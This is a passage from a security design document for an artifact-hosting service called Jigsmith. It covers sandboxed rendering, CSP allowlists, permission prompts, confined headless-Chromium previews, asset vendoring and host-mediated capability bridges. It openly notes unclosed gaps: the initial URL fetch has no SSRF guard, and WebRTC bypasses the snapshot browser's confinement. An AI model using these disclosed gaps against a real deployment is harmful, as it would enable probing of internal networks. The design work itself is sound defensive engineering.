OpenGraph tags with the artifact's **title** (escaped) and a picture of its
**widget**. The description is fixed copy, so no other artifact text is
copied out. Every other id, whether a grant's, a revoked link's or one never
issued, gets one 404 page naming Jigsmith, byte-identical whichever it is. A
preview is therefore no oracle over which ids are live or which are grants.
The tags appear only on the share document. The token-gated renders are never
crawled and carry none.

The picture is the one place Jigsmith runs artifact code on infrastructure the
operator controls rather than in a visitor's browser. It is drawn in the
operator's optional headless Chromium (`CHROMIUM_CDP_URL`, reached through
`internal/chromium`), not in anything the service image contains, and it is
held to three rules:

- **It reaches the render origin and nothing else.** Each snapshot runs in a
  browser context of its own, created with a proxy that does not exist
  (`127.0.0.1:0`) and a bypass list naming only `RENDER_ORIGIN`, port
  included. So the browser's network stack refuses everything else the
  context does, whatever it is: a fetch, a subresource, a navigation, a
  WebSocket, or a request from a popup, a worker or a service worker the
  widget starts, since those all live in the same context. The list starts
  with `<-loopback>`, because Chromium otherwise sends loopback addresses
  around any proxy, and that exemption would hand the widget the browser's own
  DevTools port. The restriction belongs to that one context, so other
  features using the same browser are unaffected by it. WebRTC is the one way
  out it does not govern, since WebRTC does not use the proxy. It can send
  packets to an internal address, but what it reads back is whether a STUN or
  TURN server answered, not what a service said. The artifact's allowlist is
  deliberately **not** honoured here. It is
  a decision about what the artifact may reach from a *visitor's* browser. This
  browser sits in the operator's network and publishes its pixels to anyone
  holding the link, so honouring the allowlist would let an owner aim it at an
  internal address and read the answer out of a screenshot. A widget that draws
  network data previews without it. The deployment guidance to give the browser
  no route to anything else is the outer wall. This rule is the inner one.
- **It draws the shared widget, not the artifact.** The page is
  `/s/:shareID/widget`: the narrowed widget preamble, no bridges, no devices,
  the owner's state exactly as that public URL already serves it. Each
  snapshot runs in a browser context of its own, disposed with it, so nothing
  one artifact leaves in the browser is there when the next one loads.
- **Holding a link cannot drive it.** Snapshots are cached per share id for ten
  minutes, a failure is cached as long as a success, concurrent requests for
  one id share a render, and at most two render at once. The share row is
  resolved before the cache is read, so a revoked link stops yielding its
  picture on the next request, and every preview response is `no-store`. What
  a chat app already fetched is its own copy and out of reach.

Pinned by `internal/render/opengraph_test.go` (the tags, escaping, the four
share states, the cache and its revocation), `internal/ogsnap/ogsnap_test.go`
(a snapshot is taken under the restriction) and
`internal/chromium/chromium_test.go`. The last runs a real Chromium when one is
installed and fails if anything a confined page starts — a request, a
navigation, a WebSocket, a popup, a worker, a service worker — reaches another
origin, if another port on the allowed host is reachable, or if a tab with no
restriction is confined by another tab's.

## 2. CSP: the allowlist is the wall

Each artifact carries a set of per-origin decisions (`artifact_network_origins`,
one row per origin). The origins decided `allow` are the allowlist; origins decided
`block` are "don't ask again" markers for the runtime prompt and are never part of
it. At render time the surface generates the document's `Content-Security-Policy`
from the allowlist:

```
default-src 'none'
script-src  'unsafe-inline' 'unsafe-eval' blob: data: <allowlisted origins>
worker-src  blob: data: <allowlisted origins>
style-src   'unsafe-inline' <allowlisted origins>
img-src     data: <allowlisted origins>
font-src    data: <allowlisted origins>
media-src   blob: <allowlisted origins>
connect-src <allowlisted origins, or 'none' if the list is empty>
form-action 'self' <allowlisted origins>
frame-ancestors <APP_ORIGIN>, or on a share * unless EMBED_ORIGINS narrows it
```

Every source above belongs to one of two buckets, and sorting a new one into the
right bucket is the whole design rule. `frame-ancestors` is the exception that
proves it: it governs who may embed *this* document rather than what the
document may reach, so neither bucket applies and it is decided by the route
instead (§1.8).

| Bucket | Examples | Gating |
|--------|----------|--------|
| Network-reaching | a remote origin fetched, imported, styled from, or submitted to | scan → approve → allowlist (spec §6.2) |
| Local / no-egress | `'unsafe-inline'`, `'unsafe-eval'`, `data:`, `blob:` | unconditional — always present |

A local source runs or renders bytes the artifact already carries, or a file the
visitor picked on their own machine. Nothing leaves the browser, so gating it
behind per-artifact approval buys no security while breaking canonical
single-file patterns.

Points of stance embedded in that policy:

- **`'unsafe-inline'`/`'unsafe-eval'` in `script-src` is deliberate.** The
  artifact *is* an inline script; blocking inline execution would block the
  product. CSP is not doing XSS duty here — containment of what the script can
  *touch* comes from the sandbox and origin isolation (§1); CSP's job is
  controlling what the script can *reach over the network*.
- **Inlined and locally constructed sources are exempt from approval** because
  they are not network requests: `style-src` always permits inline styles,
  `img-src`/`font-src` always permit `data:` URIs, `media-src` always permits
  `blob:`, and `script-src`/`worker-src` always permit `blob:`/`data:`. An
  artifact that carries its own CSS, images, and fonts, plays back a file the
  visitor picked, and spins up a Worker from a `blob:` URL (ffmpeg.wasm and
  friends) renders with zero egress — the "it's just a file" thesis in policy
  form.
- **`worker-src` is emitted explicitly**, not left to fall back to `script-src`,
  because a missing `worker-src` fails *silently*: the `Worker` constructor
  succeeds, no error is logged, no promise rejects, and the worker body simply
  never runs — an indefinite "Loading…" with nothing to debug (av-x01o).
- **A no-network artifact gets `connect-src 'none'`.** Nothing is reachable by
  default.
- **An allowlist entry is an origin, and that is enforced at the single write
  path** (av-i7hd). `POST`/`PATCH /api/artifacts` normalize every entry through
  `origin.NormalizeOrigin` — absolute `https://host[:port]` (plaintext `http://`
  only for loopback), lowercased, trailing host dot stripped, default port
  dropped, userinfo/path/query/fragment refused — and reject anything else with
  a `400` naming the value. It belongs there rather than in a client because
  these strings are pasted verbatim into the header above: a path-bearing entry
  is path-matched by CSP (so it means something other than what the approval UI
  showed), a keyword or `data:`/`blob:` source is the CSP builder's to emit and
  never the user's to type, and near-duplicate spellings of one host would split
  a single decision into several rows. The store applies the same rule as an
  invariant, so no future caller can reintroduce a non-origin row.
- **The ingest scan is transparency, not enforcement.** It parses the document
  with a real HTML tokenizer and surfaces the origins the artifact references,
  but its output **never seeds the allowlist** — only origins the user explicitly
  approves are written. A runtime attempt to reach anything else is blocked by
  the browser and then surfaced by the runtime prompt below.

- **The owner may switch the allowlist off for one artifact** (Exh-rxbp).
  `artifacts.network_unrestricted` replaces the approved origins with the
  scheme sources `http: https: ws: wss:` under exactly the directives the
  allowlist builds (`script-src`, `worker-src`, `style-src`, `img-src`,
  `font-src`, `media-src`, `connect-src`, `form-action`). Nothing else in the
  envelope changes: `default-src 'none'`, `frame-ancestors`, the sandbox, the
  `Permissions-Policy` and every capability bridge are as before, and the
  frame is still an opaque origin with no app credential. Scheme sources
  rather than `*`, because `*` does not reliably match `ws:`/`wss:`. It is the
  widest network grant an artifact can hold, so it is set the way
  `inference_approved` is: a strict boolean, refused to every agent credential
  (400) and to a cross-site browser request (403, `fromAppPage`), and the edit
  page asks first in a shared native modal. Turning it on keeps the allow and
  block rows, so turning it off restores the previous policy. While it is on,
  the runtime prompt has nothing to report and the network approval gate
  lists no origins. It applies wherever the artifact's CSP does: the framed
  and direct render, its widget, and its public share. The relay ZIP export
  still carries only the allowlist.

### 2.1 The runtime permission prompt (av-kmwj)

The CSP has already blocked the request by the time anyone is asked about it.
The prompt widens the policy for the *next* load; it never rescues a request in
flight, and nothing about it is an enforcement point. What it fixes is the
silence: before it, an artifact that reached an unapproved origin simply failed,
with the explanation available only in a browser console the audience for this
product does not open.

The render preamble listens for `securitypolicyviolation` in the artifact frame
and posts the blocked origin to the **host frame**; the dialog renders in app
chrome, because the artifact controls its own DOM and could draw a convincing
forgery there. Three answers:

- **Allow** writes a `decision='allow'` row and reloads the frame. A CSP is a
  response header fixed at load, so a widened policy needs a new document; the
  host makes that transparent by reassigning the frame's `src` — through the
  app origin's `/artifacts/:id/open`, which mints a render token at request
  time, since the token baked into the original `src` expires (av-c5aq).
- **Block once** dismisses. The next load asks again.
- **Don't ask again** writes a `decision='block'` row. Block rows never widen
  the CSP; they are inlined into the render preamble purely so that origin
  stops being reported. They stay visible and reversible on the edit page —
  Allow overrides one, Forget deletes it — so the answer is never a one-way
  trap.

Five properties of the reporter are load-bearing:

- **It reports only what the allowlist can fix.** A violation of a directive
  built from the allowlist (`script-src` and its `-elem`/`-attr` variants,
  `worker-src`, `style-src`, `img-src`, `font-src`, `media-src`, `connect-src`,
  `form-action`) is actionable. One outside that set is not: an `<iframe>`
  blocked by `default-src 'none'` would be blocked identically after the user
  approved its origin, so prompting there would promise a fix that never
  arrives.
- **An origin the policy already permits is a redirect, and is never
  prompted for.** CSP re-checks every hop of a redirect, so a request to an
  allowlisted host that 302s somewhere else is blocked at the second hop —
  and the violation report names the URL the artifact *asked for*, not the
  one it was sent to, because a policy must not become a way to probe where a
  cross-origin redirect leads. The reporter therefore sees an origin that is
  already allowed. Offering to allow it again is worse than saying nothing:
  the grant is a no-op, the request fails identically on reload, and Allow
  reloads the frame, which re-fires the violation and re-opens the prompt.
  That loop is why the reporter is inlined with the CSP's own origins
  (`ALLOWED_ORIGINS`) and diverts this case to the capability banner
  (`redirected-origin`), which explains what happened and says the
  destination has to be added by name. `picsum.photos` serving images from
  `fastly.picsum.photos` is the canonical example. The banner is where this
  case currently *ends*, which is not good enough — the visitor is told what
  broke and given no way to fix it short of already knowing the destination
  host. Giving it a real path is av-jnfh, which also records why the frame
  cannot resolve the redirect itself: the opaque response filter, not our
  sandbox and not our CSP, reports `redirected: false` for a request that was.
- **Each origin is reported once per load**, so a request in a retry loop
  cannot spam the host. The same set that enforces this is seeded with the
  artifact's refused origins, which is why a "don't ask again" answer is quiet
  rather than merely dismissed.
- **It is framed-only and never anonymous.** A top-level render and a share
  have no trusted app chrome to host a prompt, so violations there stay
  silently blocked; a widget frame omits the reporter along with the rest of
  the capability bridges. A public instance's unauthenticated visitor cannot
  record either answer, so they are not asked — the same reasoning that stops
  the storage shim writing through for them (av-wmp6).
- **Decisions go through `POST/DELETE /api/artifacts/:id/origins`, one origin
  at a time.** `PATCH` carries the whole allow set, and a prompt that restated
  it would clobber decisions made elsewhere since its page loaded — and could
  express neither a block nor a return to undecided. An **agent session cannot
  reach this route at all**: `agentSubResources` is a deny-by-default
  allowlist. Pi and library grants cannot approve sites on create or PATCH.
  An empty array on Pi create grants nothing and remains compatible with
  the shipped extension. The separate Modify card requires the owner to
  approve one exact origin in trusted app chrome (§5).

**Where the prompt is, and is not.**

- **The detail page** hosts it. The frame is sandboxed and the page around it
  is ours, which is the whole precondition.
- **Not for a recipient, who is told instead** (av-awr4). Somebody an artifact
  is shared with opens the same detail page its owner does, and only the owner
  may widen an artifact's allowlist — the origin routes are owner-scoped, so a
  prompt shown to a recipient would 404 on Allow and teach them the tool is
  flaky rather than that it is not theirs to grant. This is the *redirect*
  case's shape reused rather than a new mechanism: explain, do not ask.

  Silence would be the wrong half of that. **A shared artifact is frozen at
  whatever its owner approved**, so an allowlist short of what the tool needs
  makes the tool visibly do nothing, with the only account of it in a console
  the audience for this product does not open. The block therefore becomes a
  sentence in app chrome naming the origin — "This tool tried to reach
  api.example.com. Its owner has not allowed that." — accumulating one line per
  distinct origin, and carrying no control, because there is no answer this
  visitor could give. Fixing it means asking the owner, and saying so is the
  whole feature.

  The same session raises none of the other first-use prompts either
  (downloads, clipboard, external links, camera/microphone, location — all
  `PATCH /api/artifacts/:id`). Those settle as denials, which is a failure the
  artifact already handles and the sandbox already produced before any bridge
  existed; only the network case needs saying out loud, because only it leaves
  the tool looking broken rather than refused. A capability the *owner* already
  approved still works — the grant belongs to the artifact, and spending one
  writes nothing. Asserted by driving the shipped page script
  (`web/gallery/detail.recipient.test.mjs`): that nothing opens is a claim
  about behaviour, and reading the markup would answer a different question,
  since every dialog is still in the document for both visitors.
- **A top-level render and a share do not, by design.** `/a/:id` opened
  directly is a real-origin document whose only DOM belongs to the artifact,
  so a prompt drawn there would be a prompt the artifact could forge — and
  there is no host frame to post the report to in the first place. The entire
  bridge half of the preamble is framed-only for this reason. Violations
  there stay blocked and silent, and the devtools Network panel is where the
  blocked request and its redirect chain are visible at all. Whether silence
  is the right answer, or whether a non-deciding notice pointing back at
  app-origin chrome would be worth the habit it teaches, is av-tan0.
- **Every embedding surface shares one module** (av-6xvs, Exh-xj41). The
  conversation and the artifact viewer are the same page now, on the app origin,
  with the artifact in the same sandboxed cross-origin frame — the whole
  precondition for the prompt. It installs one module (`network-prompt.js`) over
  one dialog partial, so a later fix cannot land on one surface and miss the
  other. The workspace page that used to be the second surface is gone; its
  preview pane never had the *other* bridges (downloads, clipboard, external
  links, camera/microphone, location), and those live only on the artifact page,
  each with its own approval.

## 3. Vendoring: snapshot on import, never live-linked

URL ingest fetches the page **once** and stores its body as the artifact. With
`snapshot: true` the page's external assets are **vendored (inlined)** into that
body: images, scripts, stylesheets and fonts, including nested CSS
`@import`/`url()` chains, plus the binary payloads a page fetches from
JavaScript at runtime (wasm modules and similar, av-ghvs). Anything that cannot
be inlined keeps its original reference and is recorded as a typed failure, so
partial vendoring still yields a usable artifact.

**Vendoring is a security property, not only a durability one.** A fully
vendored page collapses its own network footprint toward `connect-src 'none'` —
there is nothing left for it to reach out to. It also removes a failure the
allowlist cannot address: relocating a page to the render origin turns its
same-origin runtime fetches into cross-origin ones, and because same-origin
requests never needed CORS headers, source sites do not send them. CSP permits
such a request while the browser refuses to read the response, so the artifact
breaks in a way that approving the origin does nothing to fix.

**Bounded fetcher:** all vendoring goes through one bounded `Fetcher` in
`internal/snapshot`, with per-asset and total size budgets, an asset-count cap,
request timeouts, a redirect limit, and a **dial-time guard rejecting non-public
addresses** (loopback, private ranges, link-local) to prevent SSRF. The
runtime-asset pass shares that fetcher, and so that budget and that guard, under
its own larger per-asset cap. The **initial page fetch** is still the exception:
`POST /api/artifacts` (URL branch) and `POST .../refetch` use a bare `http.Get`
with a 10 MiB body cap and no SSRF guard. That gap is not yet closed.

After ingest the stored copy never phones home. Updating it is an explicit user
action (`POST /api/artifacts/:id/refetch`). There are no live-linked imports and
no automatic refresh.

## 4. Local I/O defaults: clipboard, files, capture devices, and location

**Render preamble taxonomy** (canonical vocabulary for all docs). The JS
injected into the rendered frame as the first `<head>` script(s) — replacing
browser globals before any artifact code runs — is the **render preamble**.
Its pieces share a *delivery mechanism*, not a *purpose*, and by purpose they
are four families:

- **Storage adapter** (established name: *storage shim*) — intercepts a
  storage API (IndexedDB and `window.storage` deferred) and replaces its
  *backing* behind an unchanged surface. `localStorage` is backed by the server
  → portable, cross-device state. `sessionStorage` is a **separate namespace
  over a separate, purely in-memory cache**, never persisted and never sent
  anywhere — see §1.2. The adapter carries traffic in *both* directions
  (av-v991): writes post to the host, and the host posts back the server's
  current map, which the adapter applies to its cache in place and reports as
  real `storage` events. The inbound half adds no authority — it is the
  artifact's own state arriving over the channel its writes already leave by,
  pinned to `APP_ORIGIN` and checked on both halves of the sender's identity —
  and it is what makes two accounts on one `share_state_mode: shared` artifact
  see each other's moves without reloading.
- **Capability bridge** — re-grants a capability the sandbox *denied*
  (clipboard, downloads, external links) by proxying the op to the trusted host
  under first-use approval. Not persistence. This section.
- **Capability gate** — for a capability the sandbox denies and the host
  *cannot re-grant either* (camera/microphone, av-mv3k), or chooses not to
  (location, av-f446, where re-granting would hand the artifact the app
  origin's own permission; see Location below). It captures the same
  per-artifact first-use decision a bridge does, then settles the call with the
  failure the artifact would have seen anyway and points at the context where
  the decision can be spent. Worth its own name precisely because it is the one
  member of the family that must not be read as re-granting anything: the
  decision it records is enforced elsewhere (a response header), not here.
- **Presentation channel** — tells the host page how the artifact is being
  used, so the host can lay out its own chrome. The artifact bar's script
  (Exh-i8q4, `artifact-bar.md` §4) is the one member: it posts which way the
  frame scrolls, that it was used, and whether the document opted in to an
  overlaid bar, and it receives the bar's height as a number it writes into
  `--jigsmith-bar`. It carries no authority by construction. The host acts on
  these messages only to resize Jigsmith's own bar and the band below the
  frame, so the worst a forged message does is the artifact affecting its own
  presentation. The band is host-owned space outside the frame: the artifact
  cannot draw into it, and opting in to the overlay only gives the frame the
  whole window, the same rectangle the pre-bar pill was drawn over. The
  inbound height is accepted only from `window.parent` with origin
  `APP_ORIGIN`, and only as a finite number in [0, 400].
- **Polyfill** — reconstructs an API *absent* in this environment (e.g. File
  System Access pickers, deferred as av-70t9) atop available primitives.
- **Compatibility shim** — re-implements an operation the browser nominally
  supports but *refuses or mishandles* in this frame, using only bytes the frame
  already holds. The `data:` fetch shim (agaf-02xs) is the one member: WebKit
  refuses large `data:` fetches from an opaque-origin sandbox, so `fetch()` of a
  `data:` URL is answered from a locally constructed Response. Distinguishing it
  from the other three matters for review: it crosses no trust boundary, needs no
  approval, and adds no authority — a `data:` URL is inert content already in the
  document, and the shim reaches neither the host nor the network. A member of
  this family that *did* need either would belong in one of the families above.

The capability-registry work (av-u0vc) covers the **capability-bridge family
only**; storage adapters and polyfills are orthogonal axes it does not touch.
Bare "shim" never means the whole preamble — say "render preamble."

**Static gallery images.** An eligible glance can render through
`/w/:artifactID/image` on the render origin. Its signed image scope cannot
open a document. The handler checks the current owner and connection policy,
the browser's image destination and the app-origin referrer. Missing browser
metadata fails closed. Protected glances retain the path-pinned wrapper.

The renderer rechecks the current blob on every request. Only presentational
elements and attributes are serialized. The renderer escapes XML text and
attributes, and emits stylesheets as CDATA only when they contain no closing
delimiter. The browser's
[SVG image processing mode](https://www.w3.org/TR/SVG2/conform.html#secure-animated-mode)
isolates the result. The response also carries a sandbox CSP with no scripts,
network, base URL, framing or forms, permits inline styles, denies device
permissions and uses `no-store`. It contains no saved state, bridges or
credentials. The eligibility hint never authorizes a request.

**Live widget renders take a narrowed preamble** (av-fafu). A gallery card's widget
is served from the same render surface under the *artifact's* CSP, so its
network reach is identical — but it gets the storage adapter with writes
short-circuited, and **no capability bridges and no polyfills at all** (not
injected, rather than injected and disabled). The reasoning is the dividing line
this section already draws: a capability bridge re-grants something behind a
*user gesture and a first-use decision*, and a tile renders unattended in a card
behind `pointer-events: none`, where there is no gesture to attribute a prompt
to — and where the artifact's own approvals were granted for the tool the user
opened, not for its tile. A widget's authority is therefore a strict subset of
its artifact's, by construction. See `widgets.md`.

The dividing line for local capabilities: **local interaction with a user gesture
is allowed; anything that produces egress or bypasses a user decision is not.**

- **Clipboard** — `navigator.clipboard` read/write is **mediated by the host
  frame with first-use approval** — a capability bridge on the same
  host-mediation mechanism as downloads (below). An earlier attempt delegated `allow="clipboard-read; clipboard-write"`
  into the frame, but a Permissions-Policy `allow=` keys on the frame's *src
  origin*, which is opaque (no `allow-same-origin`) and matches nothing — so the
  delegation was a no-op and copy/paste still threw a permissions-policy
  violation. The delegation is removed; instead:
  - The clipboard bridge replaces `navigator.clipboard.readText`/`writeText`
    inside the frame and posts each call to the host (pinned to the app origin), correlated
    by request id so the returned Promise settles with the host's answer.
  - On the artifact's **first** clipboard request the host prompts, naming the
    artifact and the direction (read vs write). Approval persists server-side
    (`clipboard_approved`, PATCHed through the API — the single write path),
    survives reloads and devices, and is revocable from its security settings. Denial
    rejects the call with a `NotAllowedError` `DOMException` — exactly what a
    real blocked clipboard call throws, so the artifact handles it unchanged.
  - Once approved the host performs the op on the app origin (which holds
    clipboard permission and, from the Allow click, transient user activation)
    and posts the result back into the frame.
  - **Native keyboard paste** (Ctrl/Cmd+V into a focused field) is a browser
    event, not a Clipboard API call, so it always works and needs no approval;
    the bridge governs only programmatic API access.
- **File reads** — `<input type="file">` and drag-in work normally: the user
  picks the file, the artifact reads only what was picked, and the contents are
  subject to the same egress rules as any other data in the frame.
- **Downloads** — the sandbox omits `allow-downloads`, so nothing in an embedded
  artifact frame can initiate a download directly. Because export-a-file is a
  core capability for tools (CSV generators, image editors), downloads are
  instead **mediated by the host frame with first-use approval**, reusing the
  render preamble's postMessage channel (§1):
  - The download bridge intercepts the common export vectors inside the frame — anchor
    activations with `blob:`/`data:` hrefs, both user clicks (capture phase) and
    programmatic `click()` — and posts filename + bytes to the host, pinned to
    the app origin. Bytes cross the boundary as transferred data, not a
    capability grant. `blob:` payloads are recovered from a `createObjectURL`
    registry the bridge keeps, so it needs no fetch (`connect-src` is untouched).
  - On the artifact's **first** download attempt the host prompts, naming the
    artifact and the filename. Approval is persisted server-side
    (`downloads_approved`, PATCHed through the API — the single write path), so
    it survives reloads and devices, and is revocable at any time from the
    artifact's toolbar. Denial drops the bytes without breaking the artifact.
  - Once approved, the host reconstructs the file and triggers the download
    from the app origin.
  - **The sandbox remains the wall.** Approval never adds `allow-downloads`;
    vectors the bridge doesn't catch (navigation-triggered downloads, an artifact
    deleting the bridge's hooks) simply stay blocked by the browser. Like the
    ingest scan, the bridge is UX, not enforcement — evading it gains nothing.
  - The bridge only installs when a host frame exists. An artifact opened
    directly on the render origin ("Open in new tab") is a top-level page, not
    a sandboxed frame, so downloads work there natively — the user has
    explicitly navigated to the tool, and the per-artifact CSP still applies
    via the response header. Share pages get no bridge: without attribution, opened top-level they
    behave the same way; there is no authenticated host to mediate for them.
    Enabled attribution adds a sandboxed child and blocks native downloads too
    (see the attribution compatibility costs below).
- **External links** — the sandbox omits `allow-popups`, so a `target="_blank"`
  anchor is dropped on click and a plain anchor would navigate the iframe
  itself, replacing the artifact with an external page that usually refuses
  framing (`X-Frame-Options`/`frame-ancestors`). External-link navigation is
  therefore **mediated by the host frame with first-use approval**, the third
  sibling of the download and clipboard bridges:
  - The link bridge intercepts anchor activations whose resolved URL is an
    external `http(s)` destination (capture phase, after the download-href
    check so `blob:`/`data:` still win) and posts only the URL to the host,
    pinned to the app origin. Only the URL crosses the boundary — a pointer to
    content the artifact already displays, not a capability grant.
  - On the artifact's **first** external-link click the host prompts, naming
    the destination. Approval is persisted server-side (`links_approved`,
    PATCHed through the API), survives reloads and devices, and is revocable
    from its security settings. Denial drops the navigation without breaking the
    artifact. Once approved the host opens the URL in a new tab from the app
    origin; the click's transient activation covers the postMessage roundtrip.
  - **The sandbox remains the wall.** Approval never adds `allow-popups` or
    `allow-top-navigation`; popup vectors the bridge doesn't catch (a direct
    `window.open`) simply stay blocked by the browser. Form submissions are
    not this bridge's to govern: the sandbox keeps `allow-forms`, and the
    existing `form-action` policy (§2) — `'self'` plus the allowlist — already
    enforces the network allowlist for them, exactly as before. There is no
    CSP/allowlist interaction for the popup itself: it is its own top-level
    document governed by the target site's own policy.
  - This adds gesture convenience, not capability: right-click → "Open link in
    new tab" already reaches the same URL from browser chrome, which the
    sandbox does not govern. Like downloads, the bridge installs only when a
    host frame exists; top-level renders and shares without attribution navigate
    natively. Attributed public shares use the narrower same-context handler described below.
- **Camera and microphone** — approved per device, per artifact
  (`camera_approved`, `microphone_approved`), and **decided but not delivered
  in the frame**, as location is below. Here both halves of that sentence are
  measured facts, not policy preferences:
  - **The frame cannot reach a device.** `getUserMedia` from the sandbox's
    opaque origin throws `SecurityError: Invalid security origin` before any
    permission is consulted. An `allow="camera; microphone"` delegation does not
    change it — Chrome still refuses with its auto-accept flag set, so the
    refusal is structural rather than a prompt outcome — which is the same no-op
    the clipboard delegation turned out to be.
  - **The host cannot hand one in.** The download bridge's trick is "acquire on
    the app origin, transfer the payload into the frame", and there is nothing
    to transfer: a camera `MediaStreamTrack` is not a transferable object in any
    shipping engine. `postMessage` with one in the transfer list throws
    `DataCloneError` — to a cross-origin frame, to a same-origin frame, and even
    to a Worker.
  - **So the frame's `getUserMedia` is a gate, not a bridge.** It posts the
    devices its constraints named to the host and then *settles* — rejecting
    with a `DOMException`, never hanging on a stream that is not coming. On
    first use the host prompts, naming exactly those devices and saying plainly
    that a preview cannot provide one; **Allow** persists only the devices
    asked for and opens the artifact's top-level render, where it works. Once
    approved, a later request in the preview raises the §1.1 capability banner
    instead of prompting again.
  - **The top-level render is enforced, per artifact.** The other three bridges
    are framed-only because a top-level render is a page the user navigated to
    and the browser's own controls govern it. That reasoning fails here, because
    a device permission is granted to an *origin* and one render origin serves
    the whole library: a visitor who allowed the camera for one artifact opened
    directly would have allowed it for **every** artifact on that origin, with
    no per-artifact decision anywhere. So the render document carries a
    per-artifact `Permissions-Policy: camera=…, microphone=…` built from the same
    two approvals. `camera=()` is refused by the browser *even when the origin's
    permission is already granted* — verified against a browser holding that
    grant. One decision, honored in both contexts.
  - The consequence is deliberate: an artifact that was never approved cannot
    reach a device anywhere, including opened directly, and the way to grant one
    is the artifact's security settings or the host prompt — not the browser's
    address-bar permission, which cannot tell two artifacts apart.
  - **Shares** carry the owner's approvals, since a share publishes the artifact
    as its owner sees it; the visitor's own browser prompt is still the gate on
    their hardware. **Widgets carry neither**, whatever their artifact holds: a
    tile renders unattended behind `pointer-events: none`, where there is no
    gesture to attribute a device prompt to.
  - The header names camera, microphone and geolocation (below) and nothing
    else, so every other Permissions-Policy feature keeps its browser default
    rather than turning this into a second policy surface beside the CSP.
  - **Not attempted: synthesizing a stream.** The frame could be fed video
    frames (`ImageBitmap` → canvas → `captureStream`) and PCM (an
    `AudioContext` destination) to produce a `MediaStream` object in the
    preview. That would be a picture of a device, not a device: no real
    constraints, no `applyConstraints`, no `getSettings`, and a `stop()` that
    reaches no hardware. It is a rendering feature, and it belongs to its own
    ticket rather than smuggled in behind a permission one.
- **Location** (av-f446). Approved per artifact (`geolocation_approved`) and
  handled like the capture devices: a gate in the frame, a first-use prompt in
  the host, and the approval spent on the top-level render through
  `Permissions-Policy: geolocation=…`. The reason is different, and it is the
  part to read before changing anything here: location is not structurally
  out of reach the way a camera is. Measured in Chromium 149 and WebKit 26.5
  under Playwright, with a fake location pre-granted, against Jigsmith's frame
  (`sandbox="allow-scripts allow-forms"`, opaque origin):
  - With no `allow=` on the iframe, which is how Jigsmith ships it, the frame's
    `getCurrentPosition` fails in both engines. Chromium reports the
    permissions policy; WebKit reports that the origin has no permission.
  - WebKit refuses the opaque origin even with `allow="geolocation"`.
  - Chromium does not. With the delegation the frame gets a real position, and
    it gets it on the *embedding page's* grant: with the location granted only
    to the render origin the frame is refused, and with it granted only to the
    app origin the frame succeeds. The browser's prompt would name the
    library's host, and the library's origin would end up holding the
    visitor's location for the artifact's benefit.
  - The render document's own `geolocation=()` still refuses the frame in
    Chromium even with the delegation in place, so a delegated design could
    keep the per-artifact header. That is not what decided it.

  So unlike a `MediaStreamTrack`, a position could reach the frame two ways: by
  delegation in Chromium, or by a host bridge that reads it on the app origin
  and posts the numbers in. Neither was built, for one reason. Both make the
  app origin, the one origin this design keeps clear of artifact code, the
  holder of a sensitive permission granted on an artifact's behalf. The
  visitor would be answering a prompt that names Jigsmith, about a tool they
  may have pasted in five minutes ago. The top-level render keeps the
  permission on the render origin, where the browser's own prompt and the
  per-artifact header both apply to the document that actually reads the
  location. A delegation would also need an `allow=` on the frame, and this
  section's rule is that approval never adds anything to the sandbox.

  A future bridge would need an answer to that, not just code: a `watchPosition`
  stream relayed through the host, and a visitor told plainly that the library
  itself is reading their location. Until then the gate stands:
  - The frame replaces `getCurrentPosition`, `watchPosition` and `clearWatch`
    (or supplies `navigator.geolocation` outright where it is absent, as on an
    `http://` render origin other than localhost, since the API is
    secure-context only). A request posts to the host and later runs the
    artifact's error callback with `PERMISSION_DENIED`. No path reports a position, and none leaves a
    callback pending; a cleared watch gets no callback, as the spec requires.
    Options stay in the frame, because the host reads no location.
  - Unapproved, the host prompts and **Allow** persists only
    `geolocation_approved` and opens the top-level render. Approved, the next
    request raises the capability banner instead. A recipient is answered with
    a denial and never prompted, like every other approval on this page.
  - Shares carry the owner's approval; widgets and the default tile get
    `geolocation=()` whatever the artifact holds.
  - The consequence matches the devices: an artifact never approved for
    location cannot read it anywhere, including opened directly with the
    browser's permission already granted for the render origin (verified).

### 4.x AI (Exh-zue3): a bridge whose cost lands on a person

`window.jigsmith.ai` is a capability bridge in the download/clipboard family:
the frame posts to the host, pinned to `APP_ORIGIN`, and the host makes the
authenticated `POST /api/artifacts/:id/inference`. The frame gets no endpoint,
credential or `connect-src` source; the CSP and allowlist are untouched.

What is new is that a call spends money and sends the artifact's chosen text,
possibly including saved data, and any images the person gives the tool
(Exh-v81w), to a third party. So:

- **Images leave the device, without their metadata.** `complete()` takes
  PNG, JPEG or WebP parts, bounded and sniffed before any provider call. The
  host page keeps only what draws each image's pixels (EXIF and its location,
  XMP, ICC profiles, which name a device, thumbnails, comments, text chunks
  and trailing data all go) losslessly before the request leaves the
  browser, and the server strips again with the same rules, so a client that
  bypasses the page gets no exception. The scope is the metadata cameras,
  phones and editing apps write: data a tool deliberately hides is not
  looked for (it could send that as text anyway), and compressed pixel data
  is not checked to decode, so a corrupt image may reach the provider and
  come back as `provider_error`. The page also refuses, in the server's
  words, every call the server would refuse for its images or keys: so
  image bytes the server would not take never leave the device either. Text
  size, `maxTokens` and the schema are the server's alone (bar a schema too
  deep for the browser to write), so a call breaking one of those as well
  may be refused for another reason on the page. The server reads
  keys exactly as spelled, because `encoding/json` alone would read
  `Messages` or `DATA`, which the page's exact walk would have passed over
  unstripped. A file of an accepted type that cannot be walked cleanly, or
  is animated, is refused, never forwarded as given. One corpus of files and
  payloads holds both implementations to the same output and the same
  refusals. Orientation is dropped too, so a raw phone photo may reach the
  model rotated, and colours fall back to sRGB. The
  bridge gains no new authority, only bandwidth: what a tool sends is still
  what it can already read, and a frame could already send base64 as text.
  Image bytes come from a file the person picks, pixels the tool drew, or (on
  a tool whose network origins were approved) something it fetched. The type
  check sniffs the leading bytes and the strip walks the container, never the
  pixels, so both are format rules, not a content guarantee: pixels can still
  show where a photo was taken. Each call is bounded
  and metered. The usage-policy screen reads text only, so platform-paid
  calls on a screened instance carry no images at all.

- **Two consents, both enforced server-side.** The owner's
  `inference_approved` (one `ApprovalColumns` entry, revocable) and, for each
  named recipient, a consent row to spend *their* allowance. The endpoint
  refuses `not_approved` without them; the host's prompt is only the UX, and a
  recipient of an unapproved tool is told so with no button (av-awr4).
- **Browser requests come from the app origin.** The inference, approval and
  consent write paths reject a foreign `Origin` or a cross-origin
  `Sec-Fetch-Site`, including same-site sibling origins. The host accepts calls
  only from a marked frame with the channel for its artifact and viewer. Each
  reply travels through a message port held by the requesting document, so a
  page that replaces the document in the same frame cannot receive its results.
  The channel is not a secret from the artifact: its script can read it, and an
